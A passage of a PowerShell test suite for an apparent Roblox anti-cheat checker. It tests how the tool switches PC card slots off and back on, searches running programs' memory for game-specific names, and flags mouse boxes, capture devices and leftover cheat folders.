            $global:P.S['PCI\VEN_1022&DEV_1483\1'] = 'off'; $global:P.Say['on PCI\VEN_1022&DEV_1483\1'] = 'ERR|x'; . $put; $script:said = ''; function Write-Host($t) { $script:said += " $t" }; Restore-LeftoverChanges; $kept = (Read-Pending).ContainsKey('Slots')
            $a -eq 'on PCI\VEN_1022&DEV_1483\1' -and $gone -and $kept -and $script:said -match 'choose Restart once in the start menu'
        } finally { if (Test-Path -LiteralPath $global:PendingKey) { Microsoft.PowerShell.Management\Remove-Item -LiteralPath $global:PendingKey -Recurse -Force } } }
}
T executed slotundo 'the clean-up of a closed window switches every slot on again, also with & in its name' {
    class RecClose {
        static [string[]]$Cmds
        static [void] SetCommands([string[]]$list) { [RecClose]::Cmds = $list }
        static [void] SetValue([bool]$user, [string]$key, [string]$name, [byte[]]$bytes) { }
        static [void] SetPendingKey([string]$key) { }
        static [string] Start() { return 'OK' }
    }
    . ([scriptblock]::Create($script:pendingFns)); $global:CloseNativeOk = $true; $global:CloseWatchOn = $false; $global:PendingKey = 'HKLM:\p'; $global:AuditTouchedByUs = $false; $global:EtwStarted = $false; $global:ProxyChangedByUs = $false
    $global:SlotsTried = @([PSCustomObject]@{ Port = 'PCI\VEN_1&DEV_2\3' }, [PSCustomObject]@{ Port = 'PCI\VEN_1&DEV_2\4' }); Update-CloseUndo; $c = [RecClose]::Cmds -join ' ; '; $on = $global:CloseWatchOn; $global:SlotsTried = @(); Update-CloseUndo; $global:CloseNativeOk = $false
    $on -and $c -match 'cmd\.exe ; /d /s /c ""[^"]+pnputil\.exe" /enable-device "PCI\\VEN_1&DEV_2\\3" & "[^"]+pnputil\.exe" /enable-device "PCI\\VEN_1&DEV_2\\4""$' -and @([RecClose]::Cmds).Count -eq 0 }
if ($realPs -and (Test-Path -LiteralPath $realPs)) {
    # the real helper program, with a stand-in for the part that talks to Windows: a slot is a file here
    $script:slotFile = @'
using System; using System.Collections.Generic; using System.Threading;
public static class RecPci {
    static string F(string id) { return System.IO.Path.Combine(@"@@DIR@@", id + ".txt"); }
    public static string State(string id) { try { return System.IO.File.ReadAllText(F(id)); } catch (Exception) { return "gone"; } }
    public static string Power(string id, bool on, int seconds) { System.IO.File.WriteAllText(F(id), on ? "on" : "off"); return "OK"; }
}
'@
    Import-Assignment '$global:SlotHelperSource'
    T executed slothelper 'the small helper switches the slots on when the check is gone, and leaves them alone when the check has done it' {
        $dir = Join-Path $sandbox 'slotfiles'; [void][IO.Directory]::CreateDirectory($dir); $keep = $global:PciSource; $global:PciSource = $script:slotFile.Replace('@@DIR@@', $dir); $global:PendingKey = 'HKLM:\SOFTWARE\RecRulesTest_none'; $set = { foreach ($n in 'a', 'b', 'c') { [IO.File]::WriteAllText((Join-Path $dir "$n.txt"), 'off') } }; $see = { (@('a', 'b', 'c' | ForEach-Object { [IO.File]::ReadAllText((Join-Path $dir "$_.txt")) }) -join ' ') }
        try {
            . $set; Start-SlotHelper; $h = $global:SlotHelper; $ready = $h.Ready; $mine = (Test-OwnHelper $h.Id (Get-Date)) -and -not (Test-OwnHelper $h.Id (Get-Date).AddHours(-1)); Send-SlotHelper 'OFF a'; Send-SlotHelper 'OFF b'; $h.Proc.StandardInput.Close(); $e1 = $h.Proc.WaitForExit(15000); $gone = . $see
            . $set; Start-SlotHelper; $h2 = $global:SlotHelper; Send-SlotHelper 'OFF a'; Stop-SlotHelper -Done; $e2 = $h2.Proc.HasExited; $done = . $see
            Start-SlotHelper; $h3 = $global:SlotHelper; Send-SlotHelper 'OFF a'; Stop-SlotHelper; $e3 = $h3.Proc.HasExited; $asked = . $see
        } finally { foreach ($x in $h, $h2, $h3) { try { if ($x -and -not $x.Proc.HasExited) { $x.Proc.Kill() } } catch {} }; $global:PciSource = $keep; $global:SlotHelper = $null }
        if ($ready -and $mine -and $e1 -and $e2 -and $e3 -and $gone -eq 'on on off' -and $done -eq 'off off off' -and $asked -eq 'on off off') { $true } else { "$ready $mine $e1 $e2 $e3 | $gone | $done | $asked | $($global:TestNotes -join ' ')" } }
    T executed slothelper 'when Windows asks to shut down, the helper says so and switches the slots on; when the shutdown is stopped and the check ends later, every slot is on' {
        $dir = Join-Path $sandbox 'slotfiles2'; [void][IO.Directory]::CreateDirectory($dir); $keep = $global:PciSource; $global:PciSource = $script:slotFile.Replace('@@DIR@@', $dir); $global:PendingKey = 'HKLM:\SOFTWARE\RecRulesTest_none'; $f = Join-Path $dir 'a.txt'; [IO.File]::WriteAllText($f, 'off')
        # the question of Windows, sent to the helper's own window and to nothing else
        $ask = Join-Path $sandbox 'ask.ps1'; [IO.File]::WriteAllText($ask, @'
param([int]$Id)
Add-Type -TypeDefinition @"
using System; using System.Runtime.InteropServices; using System.Text;
public static class RecTestAsk {
    delegate bool EnumProc(IntPtr h, IntPtr l);
    [DllImport("user32.dll")] static extern bool EnumWindows(EnumProc p, IntPtr l);
    [DllImport("user32.dll")] static extern uint GetWindowThreadProcessId(IntPtr h, out uint pid);
    [DllImport("user32.dll", CharSet = CharSet.Unicode)] static extern int GetClassNameW(IntPtr h, StringBuilder s, int n);
    [DllImport("user32.dll")] static extern IntPtr SendMessageTimeoutW(IntPtr h, uint m, IntPtr w, IntPtr l, uint f, uint ms, out IntPtr r);
    public static int Ask(int pid) { int n = 0; EnumWindows(delegate(IntPtr h, IntPtr l) { uint p; GetWindowThreadProcessId(h, out p); if (p == (uint)pid) { StringBuilder s = new StringBuilder(200); GetClassNameW(h, s, 200); IntPtr r; if (s.ToString().Contains("BroadcastEventWindow")) { SendMessageTimeoutW(h, 0x11, IntPtr.Zero, IntPtr.Zero, 2, 8000, out r); n++; } } return true; }, IntPtr.Zero); return n; }
}
"@
[RecTestAsk]::Ask($Id)
'@)
        try {
            Start-SlotHelper; $h = $global:SlotHelper; $ready = $h.Ready; Send-SlotHelper 'OFF a'; Start-Sleep -Milliseconds 300; $n = [int]@(& $realPs -NoProfile -ExecutionPolicy Bypass -File $ask -Id $h.Id)[-1]; $said = $h.Next.Wait(5000) -and $h.Next.Result -eq 'ENDING'; $a = [IO.File]::ReadAllText($f)
            [IO.File]::WriteAllText($f, 'off'); $h.Proc.StandardInput.Close(); $e = $h.Proc.WaitForExit(15000); $b = [IO.File]::ReadAllText($f)
        } finally { try { if ($h -and -not $h.Proc.HasExited) { $h.Proc.Kill() } } catch {}; $global:PciSource = $keep; $global:SlotHelper = $null }
        if ($ready -and $n -eq 1 -and $said -and $a -eq 'on' -and $e -and $b -eq 'on') { $true } else { "$ready $n $said $a $e $b $($global:TestNotes -join ' ')" } }
    T executed slothelper 'the helper also starts for a Windows user whose name is written in another alphabet' {
        $dir = Join-Path $sandbox 'slotfiles3'; [void][IO.Directory]::CreateDirectory($dir); $keep = $global:PciSource; $global:PciSource = $script:slotFile.Replace('@@DIR@@', $dir); $global:PendingKey = 'HKLM:\SOFTWARE\RecRulesTest_none'; $t = Join-Path $sandbox (-join [char[]](0x393, 0x3B9, 0x3C9, 0x3C1, 0x3B3)); [void][IO.Directory]::CreateDirectory($t); $old = $env:TEMP, $env:TMP
        try { $env:TEMP = $t; $env:TMP = $t; Start-SlotHelper; $h = $global:SlotHelper; $ready = $h.Ready; $same = ($env:TEMP -eq $t); Stop-SlotHelper -Done } finally { $env:TEMP = $old[0]; $env:TMP = $old[1]; try { if ($h -and -not $h.Proc.HasExited) { $h.Proc.Kill() } } catch {}; $global:PciSource = $keep; $global:SlotHelper = $null }
        if ($ready -and $same) { $true } else { "$ready $same $($global:TestNotes -join ' ')" } }
}
T executed slots 'the list of devices near the match says which card this script itself switched off and on, and says nothing about the others' {
    $own = $global:SlotOwn; $tm = $global:SlotTimes; $rd0 = $global:ReportData; $w = Join-Path $sandbox 'hwhist'; [void][IO.Directory]::CreateDirectory($w); $ms0 = $global:MatchStart; $me0 = $global:MatchEnd; $s = Get-Date '2026-12-25 20:00:00'
    try {
        $global:MatchStart = $s; $global:MatchEnd = $s.AddMinutes(15); $global:SlotOwn = @{ 'PCI\VEN_1&DEV_1\A' = $true; 'PCI\VEN_2&DEV_2\B' = $true }; $global:SlotTimes = New-Object System.Collections.ArrayList; [void]$global:SlotTimes.Add(@($s.AddMinutes(-3), $s.AddMinutes(-3).AddSeconds(6))); [void]$global:SlotTimes.Add(@($s.AddMinutes(17), $s.AddMinutes(17).AddSeconds(2)))
        $mk = { param($id, $arr, $rem) [PSCustomObject]@{ InstanceId = $id; Name = 'card'; Present = $true; FirstInstall = $s.AddDays(-300); InstallDate = $s.AddDays(-300); LastArrival = $arr; LastRemoval = $rem; DriverProvider = 'x'; PropsRead = $true } }
        # A: switched by this script; B: hangs on one of its slots, but came back at another time; C: not on one of its slots
        $a = & $mk 'PCI\VEN_1&DEV_1\A' $s.AddMinutes(17).AddSeconds(3) $s.AddMinutes(-3).AddSeconds(1); $b = & $mk 'PCI\VEN_2&DEV_2\B' $s.AddMinutes(5) $s.AddMinutes(4); $c = & $mk 'PCI\VEN_3&DEV_3\C' $s.AddMinutes(17).AddSeconds(3) $s.AddMinutes(-3).AddSeconds(1)
        $n = @(foreach ($x in $a, $b, $c) { Get-OwnSlotNote $x.InstanceId $x.LastArrival $x.LastRemoval })
        $line = [regex]::Match($source, '(?m)^    foreach \(\$d in \$near\) \{[^\r\n]+').Value; $near = @($a, $b, $c); $sb = New-Object System.Text.StringBuilder; $ms = $s; $me = $s.AddMinutes(15); . ([scriptblock]::Create($line)); $txt = $sb.ToString()
    } finally { $global:SlotOwn = $own; $global:SlotTimes = $tm; $global:ReportData = $rd0; $global:MatchStart = $ms0; $global:MatchEnd = $me0 }
    if ($n[0] -match 'this script switched' -and -not $n[1] -and -not $n[2] -and [regex]::Matches($txt, 'this script switched').Count -eq 1 -and $txt -match 'VEN_1&DEV_1\\A\]  present now: True   \(this script') { $true } else { ($n -join ' / ') + ' :: ' + $txt } }
T static slots 'the last look at the slots comes right before the picture of the PC at the start of the match, in tiers 2 and 3 only' {
    $source -match 'if \(\$tier -in @\(''2'',''3''\)\) \{ try \{ Test-SlotsBeforeMatch \} catch [^\r\n]+\r?\n    \$global:SnapStart = Get-Snapshot ''START''' }
T static slots 'slots are switched on before anything else at the end, also when the run stops early, and never with the flag that would keep them off after a restart' {
    $m = $source.Substring($source.IndexOf('# RUN / MAIN ORCHESTRATION')); $f = $m.IndexOf("`nfinally {"); $n = @([regex]::Matches($m, 'Step-CardSlotsBack')).Count; $c = @([regex]::Matches($source, 'CM_Disable_DevNode\(d, (\d+)\)') | ForEach-Object { $_.Groups[1].Value })
    $f -gt 0 -and $n -ge 1 -and $m.IndexOf('Step-CardSlotsBack', $f) -gt $f -and $c.Count -eq 1 -and $c[0] -eq '4' -and $source -match 'Restore-ProxyBaseline' }

# ===================== cheats that run next to the game, mouse boxes, capture boxes (V12.3.19) =====================
foreach ($n in '$global:GameWords', '$global:InputBoxes', '$global:InputBoxTitles', '$global:ScreenBoxRx', '$global:CheatHosts', '$global:CheatSiteRx', '$global:LicenseHostRx', '$global:ToolCmdRx') { Import-Assignment $n }
function Get-FindingWords { return (@($global:Findings | ForEach-Object { '{0}/{1}' -f (Get-FindingInfo $_).Cat, (Get-Classification $_ (Get-FindingInfo $_)) }) -join ', ') }

T executed inner 'inner names of a Roblox game count only from three on and with one of the two that only Roblox has' {
    (Test-InnerNames 'HumanoidRootPart', 'LocalPlayer', 'WalkSpeed') -and (Test-InnerNames 'VisualEngine', 'LocalPlayer', 'WalkSpeed') -and -not (Test-InnerNames 'LocalPlayer', 'WalkSpeed', 'CurrentCamera', 'UpperTorso') -and -not (Test-InnerNames 'HumanoidRootPart', 'LocalPlayer') -and -not (Test-InnerNames @()) -and $global:GameWords.Count -eq 9 }
T executed inner 'a program next to the game: names together with an open game are a strong concern, names alone or in a signed program a lead, a known start program or a window that ran this check never more than a lead' {
    function Get-ProcVerdict { [PSCustomObject]@{ Class = 'Unknown'; Reason = 'r' } }; $all = 'OK|120|HumanoidRootPart;VisualEngine;LocalPlayer;WalkSpeed|full'; $r = [ordered]@{}; $t = @{}
    foreach ($x in @(@('both', "bad|has the game open|$all", 'esp.exe'), @('overlay', "script|has a see-through window over the screen|$all", 'pythonw.exe'), @('hidden', "bad|has a see-through window over the screen,hides a window from the recording|$all", 'h.exe'), @('names', "bad||$all", 'x.exe'), @('signed', "ok|has the game open|$all", 'host.exe'), @('starter', "bad|has the game open|$all", 'Bloxstrap.exe'), @('false starter', "bad|has the game open|$all", 'mycheatstrap.exe'), @('few', 'bad|has the game open|OK|120|LocalPlayer;WalkSpeed;UpperTorso|full', 'y.exe'), @('closed', 'bad|has the game open|BLOCKED|5', 'z.exe'), @('closed, signed', 'ok|has the game open|BLOCKED|5', 'av.exe'), @('closed, no sign', 'bad||BLOCKED|5', 'q.exe'), @('broken', 'bad', 'w.exe'), @('own window', "script|has a see-through window over the screen|OK|90|HumanoidRootPart;VisualEngine;LocalPlayer;Test-InnerNames|cut", 'powershell.exe'))) {
        $global:Findings.Clear(); $global:FindingKeys.Clear(); $global:FindingInfoCache = @{}; Report-InnerNames $x[1] 77 $x[2] ('C:\x\' + $x[2]); $r[$x[0]] = Get-FindingWords; if ($global:Findings.Count) { $t[$x[0]] = $global:Findings[0].Title + ' # ' + $global:Findings[0].Detail } }
    $s = 'External cheat/Strong concern'; $l = 'External cheat/Investigative lead'; $want = @{ 'both' = $s; 'overlay' = $s; 'hidden' = $s; 'names' = $l; 'signed' = $l; 'starter' = $l; 'false starter' = $s; 'few' = ''; 'closed' = $s; 'closed, signed' = ''; 'closed, no sign' = ''; 'broken' = ''; 'own window' = $l }
    $bad = @($want.Keys | Where-Object { $r[$_] -ne $want[$_] } | ForEach-Object { "$_=$($r[$_])" })
    # the title says what this program really did, and nothing else
    if ($t['both'] -notmatch '^A program without a valid signature has the game open, and it knows' -or $t['overlay'] -notmatch '^A program that runs scripts has a see-through window over the screen, and it knows' -or $t['hidden'] -notmatch '^A program without a valid signature hides a window from the recording, and it knows' -or $t['closed'] -notmatch '^A program without a valid signature has the game open, and even an administrator' -or $t['own window'] -match 'Test-InnerNames' -or $t['own window'] -notmatch 'this window also ran this check') { $bad += ($t.Values -join ' ### ') }
    if ($bad.Count -eq 0) { $true } else { $bad -join '; ' } }
T executed inner 'the live watch never looks into the game itself, goes on until one of the two names of Roblox was found, and keeps only names' {
    class RecForensic { static [string] WordsIn([int]$id, [string[]]$w, [int]$mb, [int]$s) { [void]$global:Looked.Add("$id" + ':' + $w.Count); return [string]$global:WordAnswer } }
    $nested = { param($names) [scriptblock]::Create((@(foreach ($n in $names) { @($funcAsts | Where-Object { $_.Name -eq $n })[0].Extent.Text }) -join "`n")) }; . (& $nested 'Add-Look', 'Get-LookKind', 'Step-Look')
    $global:Looked = New-Object System.Collections.ArrayList; $script:rec = @(); function Rec($kind, $name, $procId, $ppid, $path, $detail) { $script:rec += "$kind $name $detail" }; $ctl = @{ Looks = 0; LooksCut = 0; LooksNo = 0; GameWords = $global:GameWords }; $look = @{}; $sigMemo = @{}; $script:alive = 'esp.exe'; function Get-NameOf($id) { $script:alive }
    $files = @{ 11 = 'C:\r\RobloxPlayerBeta.exe'; 12 = 'C:\Program Files\WindowsApps\ROBLOXCORPORATION.ROBLOX_2.6_x\Windows10Universal.exe'; 14 = 'C:\x\esp.exe'; 15 = $null; 16 = 'C:\x\RobloxPlayerBeta.exe.exe' }; function Get-FileOf([int]$id) { $files[$id] }
    foreach ($i in 0, 4, 11, 12, 14, 15, 16, $PID) { Add-Look $i '' }; Add-Look 14 'has the game open'; Add-Look 14 'has the game open'; $keys = (@($look.Values | ForEach-Object { $_.Id }) | Sort-Object) -join ','
    $x = @($look.Values | Where-Object { $_.Id -eq 14 })[0]; $x.Kind = 'bad'; $k = @()
    foreach ($a in 'OK|9|LocalPlayer;WalkSpeed|cut', 'OK|9|LocalPlayer;WalkSpeed;UpperTorso|full', 'OK|9|HumanoidRootPart;LocalPlayer;WalkSpeed|full', 'BLOCKED|87', 'GONE|0', 'BLOCKED|299') { $global:WordAnswer = $a; $x.Known = $false; Step-Look $x; $k += [int]$x.Known }
    $script:alive = $null; $x.Known = $false; Step-Look $x; $k += [int]$x.Known; $x.Signs = @(); $script:alive = 'esp.exe'; Step-Look $x; $k += [int]$x.Known; $n = $script:rec.Count
    # a signed PowerShell window: the word of this check is asked as well, and a window that ran this check is left alone
    $x.Kind = 'script'; $global:WordAnswer = 'OK|9|HumanoidRootPart;LocalPlayer;WalkSpeed;Test-InnerNames|full'; Step-Look $x; $own = [int]$x.Known; $m = $script:rec.Count; $x.Signs = @('has the game open'); Step-Look $x
    if ($keys -eq '14,16' -and ($k -join '') -eq '00100100' -and $n -eq 2 -and $script:rec[0] -eq 'WORDS esp.exe bad|has the game open|OK|9|HumanoidRootPart;LocalPlayer;WalkSpeed|full' -and $script:rec[1] -match 'BLOCKED\|299$' -and $own -eq 1 -and $m -eq 2 -and $script:rec.Count -eq 3 -and $ctl.Looks -eq 10 -and $ctl.LooksCut -eq 1 -and $ctl.LooksNo -eq 3 -and $global:Looked[0] -eq '14:9' -and $global:Looked[9] -eq '14:10') { $true } else { "$keys | $($k -join '') | $n | $($script:rec -join ' # ') | $own $m | $($ctl.Looks) $($ctl.LooksCut) $($ctl.LooksNo) | $($global:Looked -join ' ')" } }
T executed inner 'the live watch asks first the program that opens the game, then the one that was started last, and everybody once more when the game has been open for three minutes' {
    . ([scriptblock]::Create((@($funcAsts | Where-Object { $_.Name -eq 'Get-NextLook' })[0].Extent.Text))); $look = @{}; $s = Get-Date '2026-12-25 20:00:00'; $game = $s.AddMinutes(1)
    foreach ($x in @('old', 'bad', 0), @('late', 'bad', 30), @('mid', 'script', 10), @('signed', 'ok', 60), @('rbx', 'roblox', 70), @('new', '', 80)) { $look[$x[0]] = @{ Id = $x[0]; Kind = $x[1]; Born = $s.AddMinutes($x[2]); New = $false; N = 0; Last = [datetime]::MinValue; Signs = @(); Known = $false } }
    $go = { param($min, $due) $z = Get-NextLook $due $game $s.AddMinutes($min); if ($z) { $z.N++; $z.New = $false; $z.Last = $s.AddMinutes($min); $z.Id } else { '-' } }
    $o = @((& $go 1 $false), (& $go 1 $true), (& $go 2 $true), (& $go 2.5 $true), (& $go 3 $true)); $look['mid'].Known = $true; $o += @((& $go 5 $true), (& $go 5.5 $true), (& $go 6 $true))
    # a signed program is only asked when it opens the game, and a sign counts at once, also when it is not time yet
    $look['signed'].New = $true; $look['signed'].Signs = @('has the game open'); $look['rbx'].New = $true; $o += @((& $go 6 $false), (& $go 6 $false)); $look['signed'].New = $true; $look['signed'].Signs = @('hides a window from the recording'); $o += (& $go 6 $false)
    $q = $o -join ' '; if ($q -eq '- late mid old - late old - signed - -' -and -not $look['rbx'].New) { $true } else { $q } }
T executed inner 'Roblox''s own programs are left alone only when Roblox signed them; a cheat with such a name is not, and programs that run scripts are known' {
    . ([scriptblock]::Create((@($funcAsts | Where-Object { $_.Name -eq 'Get-LookKind' })[0].Extent.Text))); $sigMemo = @{}; $dir = Join-Path $sandbox 'kinds'; [void][IO.Directory]::CreateDirectory($dir)
    function Get-AuthenticodeSignature { param($LiteralPath, $ErrorAction) $g = $script:sg[(Split-Path -Leaf $LiteralPath)]; [PSCustomObject]@{ Status = $g[0]; SignerCertificate = $(if ($g[1]) { [PSCustomObject]@{ Subject = $g[1] } } else { $null }) } }
    $script:sg = [ordered]@{ 'RobloxStudioBeta.exe' = @('Valid', 'CN=Roblox Corporation, O=Roblox Corporation'); 'RobloxCrashHandler.exe' = @('NotSigned', ''); 'RobloxPlayerLauncher.exe' = @('Valid', 'CN=Somebody'); 'esp.exe' = @('NotSigned', ''); 'powershell.exe' = @('Valid', 'CN=Microsoft Windows'); 'dotnet.exe' = @('Valid', 'CN=.NET'); 'rundll32.exe' = @('Valid', 'CN=Microsoft Windows'); 'python3.12.exe' = @('Valid', 'CN=Python'); 'discord.exe' = @('Valid', 'CN=Discord Inc.'); 'pythonw.exe' = @('NotSigned', '') }
    foreach ($n in $script:sg.Keys) { [IO.File]::WriteAllText((Join-Path $dir $n), $n) }; $got = (@($script:sg.Keys | ForEach-Object { Get-LookKind (Join-Path $dir $_) }) -join ',') + ',' + (Get-LookKind (Join-Path $dir 'RobloxStudioInstaller.exe'))
    if ($got -eq 'roblox,bad,ok,bad,script,script,script,script,ok,bad,roblox') { $true } else { $got } }
T static inner 'a window over the screen counts as a sign only from a fifth of the screen on, also when it grows later' {
    $g = [string](@($top | Where-Object { $_.Name -eq 'Start-SessionGuard' })[0].Extent.Text); $a = $g.IndexOf('if ([int]$pp[6] -ge 20) { Add-Look'); $b = $g.IndexOf('if ($knownOvl.ContainsKey($key))'); $a -gt 0 -and $a -lt $b -and @([regex]::Matches($g, 'has a see-through window over the screen')).Count -eq 1 }
T executed inner 'the scan of running programs asks only programs with a bad signature, and never Roblox' {
    class RecForensic { static [string] WordsIn([int]$id, [string[]]$w, [int]$mb, [int]$s) { [void]$global:Looked.Add($id); return 'OK|40|HumanoidRootPart;VisualEngine;LocalPlayer|cut' } }
    . $lib; New-LibContext @{ GameWords = $global:GameWords }; $global:Looked = New-Object System.Collections.ArrayList
    . ([scriptblock]::Create((@($libTree.EndBlock.Statements | Where-Object { $_.Name -eq 'FInnerNames' })[0].Extent.Text)))
    FInnerNames 5 'RobloxPlayerBeta.exe' 'C:\r\RobloxPlayerBeta.exe'; FInnerNames 6 'x.exe' 'C:\Program Files\WindowsApps\ROBLOXCORPORATION.ROBLOX_1\x.exe'; FInnerNames 7 'esp.exe' 'C:\x\esp.exe'; FInnerNames 8 'RobloxStudioBeta.exe' 'C:\x\RobloxStudioBeta.exe'; $t = @(Get-LibTitles)
    $src = [string](@($libTree.EndBlock.Statements | Where-Object { $_.Name -eq 'FScanProcessMemory' })[0].Extent.Text)
    ($global:Looked -join ',') -eq '7,8' -and $t.Count -ge 1 -and $t[0] -match '^A program without a valid signature keeps inner names' -and $global:FInnerSeen -eq 2 -and $global:FInnerCut -eq 2 -and $src.Contains('if (FBad $sg0) { FInnerNames') -and $src.Contains('Inner names of a Roblox game: looked for in') }
if ($realPs -and (Test-Path -LiteralPath $realPs)) {
    T executed inner 'the search in the memory of a program finds plain and wide names, stops when all are found, and says when a program may not be looked at' {
        $dir = Join-Path $sandbox 'words'; [void][IO.Directory]::CreateDirectory($dir); [IO.File]::WriteAllText((Join-Path $dir 'h.cs'), @($helperBlocks | Where-Object { $_ -match 'class RecForensic' })[0])
        [IO.File]::WriteAllText((Join-Path $dir 'run.ps1'), ($top | Where-Object { $_.Name -eq 'Add-HelperType' }).Extent.Text + "`n" + @'
Add-HelperType ([IO.File]::ReadAllText((Join-Path $PSScriptRoot 'h.cs')))
# the child program gets two names as text and keeps them: one as it is (wide text), one as plain bytes
$code = '$a = [Console]::In.ReadLine(); $b = [Text.Encoding]::ASCII.GetBytes([Console]::In.ReadLine()); [Console]::Out.WriteLine(1); [void][Console]::In.ReadLine(); $a.Length + $b.Length'
$si = New-Object Diagnostics.ProcessStartInfo ((Get-Process -Id $PID).Path), ('-NoProfile -Command "' + $code + '"'); $si.UseShellExecute = $false; $si.CreateNoWindow = $true; $si.RedirectStandardOutput = $true; $si.RedirectStandardInput = $true
$p = [Diagnostics.Process]::Start($si); $p.StandardInput.WriteLine('portablepart'); $p.StandardInput.WriteLine('fountainblue'); [void]$p.StandardOutput.ReadLine()
try { [RecForensic]::WordsIn($p.Id, [string[]]@('portablepart', 'fountainblue', ('not' + 'thereatall')), 600, 20) -replace '\|\d+\|', '|n|'; [RecForensic]::WordsIn($p.Id, [string[]]@('portablepart'), 0, 5) -replace '\|\d+\|', '|n|' } finally { $p.Kill() }
([RecForensic]::WordsIn(4, [string[]]@('portablepart'), 10, 1) -split '\|')[0]
'@)
        $o = @(& $realPs -NoProfile -ExecutionPolicy Bypass -File (Join-Path $dir 'run.ps1')) -join ' ; '; if ($o -eq 'OK|n|portablepart;fountainblue|full ; OK|n||cut ; BLOCKED') { $true } else { $o } }
}

T executed inputbox 'mouse boxes, controller adapters and remote-control boxes are known by their numbers; an Arduino that borrows the numbers of a mouse is found by its serial number' {
    $r = @('USB\VID_6688&PID_2021\1', 'usb\vid_9981&pid_4001\2', 'USB\VID_1209&PID_2FFB\3', 'USB\VID_1A86&PID_E329\4', 'USB\VID_046D&PID_C08B\HIDFG', 'USB\VID_046D&PID_C08B\HIDFGHIDAB', 'USB\VID_1D6B&PID_0104\6' | ForEach-Object { (Get-InputBox $_).Split('|')[0] }) -join ','
    $none = @('USB\VID_046D&PID_C08B\207A35885231', 'USB\VID_2341&PID_8036\HIDFG', 'USB\VID_1B4F&PID_9206\HIDFG', 'USB\VID_046D&PID_C08B&MI_00\HIDFG', 'USB\VID_1A86&PID_7523\5', 'HID\VID_6688&PID_2021\1', 'PCI\VEN_6688&DEV_2021\1', '', 'USB\VID_046D&PID_C08B\hidfg', 'USB\VID_046D&PID_C08B\HIDDEN' | Where-Object { (Get-InputBox $_) })
    $k = @((Get-InputBoxKind 'arduino' @('keyboard', 'mouse')), (Get-InputBoxKind 'arduino' @()), (Get-InputBoxKind 'linux' @()), (Get-InputBoxKind 'linux' @('keyboard')), (Get-InputBoxKind 'box' @()), (Get-InputBoxKind 'adapter' @('mouse'))) -join ','
    $r -eq 'box,box,adapter,remote,arduino,arduino,linux' -and $none.Count -eq 0 -and $k -eq 'mouse,arduino,,remote,box,adapter' }
T executed inputbox 'a connected mouse box is a strong concern, an adapter, a remote box or a home-made board a lead' {
    foreach ($k in 'box', 'adapter', 'remote', 'arduino', 'mouse') { Add-Finding 'CHECK' 'Input hardware' ($global:InputBoxTitles[$k] -f 'is connected') $k; Add-Finding 'CHECK' 'Input hardware' ($global:InputBoxTitles[$k] -f 'was connected to this PC before') $k }
    $w = Get-FindingWords; $s = 'Mouse box/Strong concern, Mouse box, earlier or home-made/Investigative lead, Input hardware/Investigative lead, Input hardware/Investigative lead, Input hardware/Investigative lead, Input hardware/Investigative lead, Input hardware/Investigative lead, Input hardware/Investigative lead, Mouse box, earlier or home-made/Investigative lead, Mouse box, earlier or home-made/Investigative lead'; $p = @($global:Findings | Select-Object -Last 4 | ForEach-Object { (Get-FindingInfo $_).Pri }) -join ''; if ($w -eq $s -and $p -eq '2211') { $true } else { "$p | $w" } }
T executed inputbox 'capture boxes and remote-control boxes that act as a screen are named; real monitors and capture cards are not' {
    Test-ScreenBoxes @("'XB273 GX' [DISPLAY\ACR06B7\5&1]", "'DELL U2720Q' [DISPLAY\DEL4180\1]", "'' [DISPLAY\BOE0A1C\1]", "'HDMI' [DISPLAY\XXX0001\1]", "'Elgato 4K60' [DISPLAY\EGA0001\1]", $null); $none = $global:Findings.Count
    Test-ScreenBoxes @("'HDMI TO USB' [DISPLAY\MCS2130\1]", "'PiKVM V3' [DISPLAY\LNX0001\1]", "'' [DISPLAY\HJW0001\5]"); $none -eq 0 -and $global:Findings.Count -eq 3 -and (Get-FindingInfo $global:Findings[0]).Cat -eq 'Second PC / remote control' -and $source.Contains('$ev = Get-MonitorNames; Test-ScreenBoxes $ev') }

T executed cheatfolders 'folders that cheats leave behind are found by their name or by how they are built; ordinary folders are not' {
    . $lib; New-LibContext; FInit; $keep = @{}; foreach ($n in 'LOCALAPPDATA', 'APPDATA', 'ProgramData', 'USERPROFILE', 'SystemDrive', 'PUBLIC') { $keep[$n] = [Environment]::GetEnvironmentVariable($n) }
    $r = Join-Path $sandbox 'cf'; $mk = { param($p) [void][IO.Directory]::CreateDirectory((Join-Path $r $p)) }; $f = { param($p) & $mk (Split-Path $p); [IO.File]::WriteAllText((Join-Path $r $p), 'x') }
    # a cheat with an unknown name, one with a known folder, Matrix Hub, KeyAuth; and honest folders: a code editor, a folder "workspace" alone, "autoexec" alone
    & $mk 'u\Downloads\Some Tool\workspace'; & $f 'u\Downloads\Some Tool\autoexec\start.lua'; & $mk 'la\nameless-workspace'; & $mk 'la\nameless-autoexec'; & $mk 'u\.FFlagManager'; & $f 'u\Downloads\m\mcache.dat'; & $f 'u\Downloads\m\_license.dat'; & $f 'pd\KeyAuth\Debug\loader.exe\log.txt'
    & $mk 'd\Games\Other Tool\workspace'; & $mk 'd\Games\Other Tool\autoexec'; & $mk 'u\Documents\project\workspace'; & $mk 'u\Documents\project\src'; & $mk 'ra\game\autoexec'; & $f 'u\Downloads\other\mcache.dat'; & $mk 'u\Desktop\workspaces'; & $mk 'u\Desktop\autoexecutor'
    try {
        $env:LOCALAPPDATA = "$r\la"; $env:APPDATA = "$r\ra"; $env:ProgramData = "$r\pd"; $env:USERPROFILE = "$r\u"; $env:PUBLIC = "$r\pub"; $env:SystemDrive = 'Q:'; $global:FPfDir = ''; $global:FPf86Dir = ''; $script:cfDrive = "$r\d"; function FDriveRoots { $script:cfDrive }; $script:cfUser = "$r\u"; function FUserFolders { foreach ($q in 'Downloads', 'Documents', 'Desktop') { "$($script:cfUser)\$q" } }; function FExtraAppRoots {}; function FYieldToRoblox {}
        FScanCheatFolders
    } finally { foreach ($n in $keep.Keys) { Set-Item "env:$n" $keep[$n] } }
    $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); foreach ($x in $c) { Add-Finding 'CHECK' $x.Area $x.Title $x.Detail }; $d = @($c | ForEach-Object { $_.Detail }) -join "`n"; $w = Get-FindingWords
